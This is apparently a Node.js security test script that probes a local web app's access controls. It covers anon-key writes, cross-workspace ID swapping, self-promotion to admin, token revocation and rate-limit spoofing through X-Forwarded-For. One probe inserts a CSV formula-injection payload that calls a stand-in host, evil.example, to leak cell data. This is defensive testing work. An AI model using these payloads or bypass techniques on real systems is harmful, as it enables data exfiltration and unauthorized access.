// Authorization / isolation / exposure probes using separate real accounts.
const { scenario, api, db, save, signup } = require('./lib');
const fs = require('fs');
const results = [];
const rec = (id, title, ok, details) => { results.push({ id, title, outcome: ok ? 'as-expected' : 'DEFECT', details }); console.log(`${ok ? 'ok    ' : 'DEFECT'} ${id} ${title}`); };
const keys = Object.fromEntries(fs.readFileSync('/home/claude/infra/keys.env', 'utf8').trim().split('\n').map((l) => l.split('=')));
const entry = (amt, extra = {}) => ({ entry_type: 'contribution', original_amount: amt, original_currency: 'NGN', base_amount: amt, ...extra });

async function rest(method, p, { key, token, body, prefer } = {}) {
  const h = { apikey: key, 'content-type': 'application/json' };
  if (token) h.authorization = `Bearer ${token}`;
  if (prefer) h.prefer = prefer;
  const r = await fetch('http://localhost:54321/rest/v1' + p, { method, headers: h, body: body ? JSON.stringify(body) : undefined });
  const t = await r.text(); let j; try { j = JSON.parse(t); } catch { j = t; }
  return { status: r.status, json: j };
}

(async () => {
  const pg = await db();
  const q = async (sql, p) => (await pg.query(sql, p)).rows;
  const A = await scenario('secA', { members: 2, target: 10000 });
  const B = await scenario('secB', { members: 0 });
  const admin = A.admin, mem = A.members[0], mem2 = A.members[1], outsider = B.admin;
  const e = await api('POST', `${A.base}/ledger`, { token: admin.token, body: entry(5000, { contributor_id: mem2.memberId, note: 'private' }) });
  const entryId = e.data.entry?.id || e.data.id;

  // S1 — Supabase anon key (shipped in the frontend bundle) used directly against PostgREST
  const anonRead = await rest('GET', '/ledger_entries?select=id,base_amount,status,workspace_id&limit=5', { key: keys.ANON_KEY });
  const anonUsers = await rest('GET', '/users?select=email,full_name&limit=5', { key: keys.ANON_KEY });
  const pendingRow = await api('POST', `${A.base}/ledger`, { token: mem.token, body: entry(800, { note: 'anon-target' }) });
  const pendId = pendingRow.data.entry?.id || pendingRow.data.id;
  const anonConfirm = await rest('PATCH', `/ledger_entries?id=eq.${pendId}`, { key: keys.ANON_KEY, body: { status: 'confirmed', base_amount: 900000 }, prefer: 'return=representation' });
  const anonPromote = await rest('PATCH', `/workspace_members?id=eq.${mem.memberId}`, { key: keys.ANON_KEY, body: { role: 'admin' }, prefer: 'return=representation' });
  const anonInsert = await rest('POST', '/ledger_entries', { key: keys.ANON_KEY, prefer: 'return=representation', body: { workspace_id: A.workspaceId, container_id: A.containerId, entry_type: 'contribution', contributor_id: mem.memberId, original_amount: 123456, original_currency: 'NGN', base_amount: 123456, status: 'confirmed', note: 'inserted with anon key' } });
  const dbAfter = { entry: (await q('select status, base_amount from ledger_entries where id=$1', [pendId]))[0], member_role: (await q('select role from workspace_members where id=$1', [mem.memberId]))[0] };
  rec('S1', 'Public anon key cannot read or write Kith tables directly', anonRead.status !== 200 && anonConfirm.status >= 400,
    { read_ledger_status: anonRead.status, rows_returned: Array.isArray(anonRead.json) ? anonRead.json.length : 0, read_users_status: anonUsers.status, sample_users: Array.isArray(anonUsers.json) ? anonUsers.json.slice(0, 2) : anonUsers.json,
      patch_pending_to_confirmed_status: anonConfirm.status, promote_member_to_admin_status: anonPromote.status, insert_confirmed_entry_status: anonInsert.status, db_after: dbAfter,
      rls_enabled_tables: (await q(`select count(*)::int n from pg_tables where schemaname='public' and rowsecurity`))[0].n });
  // undo the promotion so later probes test the member role
  await pg.query(`update workspace_members set role='member' where id=$1`, [mem.memberId]);
  await new Promise((r) => setTimeout(r, 31000));

  // S2 — outsider (admin of another workspace) against workspace A
  const o1 = await api('GET', `/v1/workspaces/${A.workspaceId}`, { token: outsider.token });
  const o2 = await api('GET', `${A.base}/ledger`, { token: outsider.token });
  const o3 = await api('GET', `/v1/workspaces/${B.workspaceId}/containers/${A.containerId}/ledger`, { token: outsider.token });
  const o4 = await api('GET', `/v1/workspaces/${B.workspaceId}/containers/${A.containerId}/ledger/${entryId}`, { token: outsider.token });
  const o5 = await api('POST', `/v1/workspaces/${B.workspaceId}/containers/${B.containerId}/ledger/${entryId}/confirm`, { token: outsider.token, body: {} });
  rec('S2', 'Admin of another workspace cannot reach workspace A data by ID swapping', [o1, o2, o3, o4, o5].every((r) => r.status === 404),
    { workspace: o1.status, ledger: o2.status, foreign_container_under_own_ws: o3.status, foreign_entry_under_own_ws: o4.status, confirm_foreign_entry: o5.status });

  // S3 — member-level boundaries inside the same workspace
  const m1 = await api('GET', `${A.base}/ledger/${entryId}`, { token: mem.token });
  const m2 = await api('PATCH', `/v1/workspaces/${A.workspaceId}/members/${mem.memberId}`, { token: mem.token, body: { role: 'admin' } });
  const m3 = await api('POST', `${A.base}/ledger/${entryId}/confirm`, { token: mem.token, body: {} });
  const m4 = await api('POST', `${A.base}/ledger`, { token: mem.token, body: entry(999, { contributor_id: mem2.memberId, note: 'on behalf of someone else' }) });
  const m4row = m4.data ? (await q('select contributor_id from ledger_entries where id=$1', [m4.data.entry?.id || m4.data.id]))[0] : null;
  const m5 = await api('GET', `/v1/workspaces/${A.workspaceId}/members/${mem2.memberId}/contribution-summary`, { token: mem.token });
  const m6 = await api('GET', `/v1/workspaces/${A.workspaceId}/members/${mem2.memberId}`, { token: mem.token });
  const m7 = await api('GET', `/v1/workspaces/${A.workspaceId}/members`, { token: mem.token });
  rec('S3a', "Member cannot read another member's ledger entry or confirm entries", m1.status === 403 && m3.status === 403, { read_other_entry: m1.status, confirm: m3.status });
  rec('S3b', 'Member cannot promote themselves to admin', m2.status === 403 || (await q('select role from workspace_members where id=$1', [mem.memberId]))[0].role === 'member', { status: m2.status, role_after: (await q('select role from workspace_members where id=$1', [mem.memberId]))[0].role });
  rec('S3c', "Member's contributor_id for someone else is ignored (recorded as self)", !m4row || m4row.contributor_id === mem.memberId, { status: m4.status, stored_contributor_is_self: m4row?.contributor_id === mem.memberId });
  rec('S3d', "Member cannot read another member's full contribution totals", m5.status === 403, { status: m5.status, data: m5.data });
  results.push({ id: 'S3e', title: 'What a plain member sees about other members', outcome: 'info', details: { member_detail_status: m6.status, member_detail_keys: m6.data ? Object.keys(m6.data.member || m6.data) : null, member_list_sample: JSON.stringify(m7.data).slice(0, 800) } });

  // S4 — removed member keeps access?
  const del = await api('DELETE', `/v1/workspaces/${A.workspaceId}/members/${mem2.memberId}`, { token: admin.token });
  const r1 = await api('GET', `${A.base}/ledger`, { token: mem2.token });
  const r2 = await api('POST', `${A.base}/ledger`, { token: mem2.token, body: entry(31337, { note: 'after removal' }) });
  await new Promise((r) => setTimeout(r, 31000));
  const r3 = await api('GET', `${A.base}/ledger`, { token: mem2.token });
  rec('S4', 'Removed member loses access immediately', r1.status === 404 && r2.status >= 400, { remove_status: del.status, immediately_after: [r1.status, r2.status], after_31s: r3.status, entries_written_after_removal: (await q(`select count(*)::int n from ledger_entries where note='after removal'`))[0].n });

  // S5 — last admin can demote / remove themselves?
  const L = await scenario('secLast', { members: 1 });
  const demote = await api('PATCH', `/v1/workspaces/${L.workspaceId}/members/${L.admin.memberId}`, { token: L.admin.token, body: { role: 'member' } });
  const admins = (await q(`select count(*)::int n from workspace_members where workspace_id=$1 and role='admin' and is_active and deleted_at is null`, [L.workspaceId]))[0].n;
  rec('S5', 'Sole admin cannot demote themselves (workspace would have no admin)', admins >= 1, { status: demote.status, admins_after: admins, response: demote.json });

  // S6 — invite edge cases
  const inv = await api('POST', `/v1/workspaces/${A.workspaceId}/invites`, { token: admin.token, body: {} });
  const tok = inv.data.token || inv.data.invite?.token;
  const prev = await api('GET', `/v1/public/invites/${tok}`, {});
  const x1 = await signup('secInv1'); const x2 = await signup('secInv2');
  const a1 = await api('POST', `/v1/invites/${tok}/accept`, { token: x1.token, body: {} });
  const a2 = await api('POST', `/v1/invites/${tok}/accept`, { token: x2.token, body: {} });
  const a3 = await api('POST', `/v1/invites/${tok}/accept`, { token: mem.token, body: {} });
  results.push({ id: 'S6', title: 'Invite link behaviour', outcome: 'info', details: { invite: inv.data, public_preview_without_login: prev.json, accept_user1: a1.status, accept_user2_same_link: a2.status, accept_by_existing_member: a3.status } });

  // S7 — token after logout
  const lo = await api('POST', '/v1/auth/logout', { token: x1.token, body: {} });
  const after = await api('GET', '/v1/auth/me', { token: x1.token });
  rec('S7', 'Access token is rejected after logout', after.status === 401, { logout: lo.status, me_after_logout: after.status });

  // S8 — login cookie flags + leaked internals
  const lg = await fetch('http://localhost:3000/v1/auth/login', { method: 'POST', headers: { 'content-type': 'application/json', 'x-forwarded-for': '10.99.1.1' }, body: JSON.stringify({ email: admin.email, password: admin.password }) });
  results.push({ id: 'S8', title: 'Refresh cookie attributes on login', outcome: 'info', details: { status: lg.status, set_cookie: lg.headers.get('set-cookie')?.replace(/=[^;]+/, '=<redacted>') } });

  // S9 — CSV formula injection in ledger export
  await api('POST', `${A.base}/ledger`, { token: admin.token, body: entry(1, { contributor_id: admin.memberId, note: '=HYPERLINK("http://evil.example/?x="&A1,"Click for receipt")' }) });
  const csv = await fetch(`http://localhost:3000/v1/workspaces/${A.workspaceId}/ledger/export?container_id=${A.containerId}`, { headers: { authorization: `Bearer ${admin.token}` } });
  const csvText = await csv.text();
  fs.writeFileSync(__dirname + '/../api/02-ledger-export.csv', csvText);
  rec('S9', 'CSV export neutralises spreadsheet formulas in user text', !/(^|,)"?=HYPERLINK/m.test(csvText), { status: csv.status, line: csvText.split('\n').find((l) => l.includes('HYPERLINK')) });

  // S10 — rate limiter keyed on spoofable X-Forwarded-For
  const spoof = [];
  for (let i = 0; i < 8; i++) spoof.push((await fetch('http://localhost:3000/v1/auth/login', { method: 'POST', headers: { 'content-type': 'application/json', 'x-forwarded-for': `203.0.113.${i}` }, body: JSON.stringify({ email: admin.email, password: 'wrong-Password1' }) })).status);
  const same = [];
  for (let i = 0; i < 8; i++) same.push((await fetch('http://localhost:3000/v1/auth/login', { method: 'POST', headers: { 'content-type': 'application/json', 'x-forwarded-for': '198.51.100.7' }, body: JSON.stringify({ email: admin.email, password: 'wrong-Password1' }) })).status);
  results.push({ id: 'S10', title: 'Auth limiter (5/min) vs X-Forwarded-For', outcome: 'info', details: { rotating_xff_statuses: spoof, fixed_xff_statuses: same, note: 'app.set("trust proxy", 1): safe only if exactly one trusted proxy sits in front of the API' } });

  // S11 — CORS preflight for the idempotency header
  const pre = await fetch(`http://localhost:3000${A.base}/ledger`, { method: 'OPTIONS', headers: { origin: 'http://localhost:5173', 'access-control-request-method': 'POST', 'access-control-request-headers': 'authorization,content-type,x-idempotency-key' } });
  rec('S11', 'Browser is allowed to send X-Idempotency-Key (CORS)', (pre.headers.get('access-control-allow-headers') || '').toLowerCase().includes('x-idempotency-key'), { status: pre.status, allow_headers: pre.headers.get('access-control-allow-headers') });

  // S12 — public container page exposure
  await api('PATCH', A.base, { token: admin.token, body: { public_show_names: true } });
  const pl = await api('POST', `${A.base}/generate-public-link`, { token: admin.token, body: {} });
  const pub = await api('GET', `/v1/public/containers/${pl.data.public_token}`, {});
  results.push({ id: 'S12', title: 'Public event page (no login)', outcome: 'info', details: { link: pl.data, response: pub.json } });

  save('02-security-probes', { results });
  await pg.end();
})().catch((e) => { console.error(e); process.exit(1); });
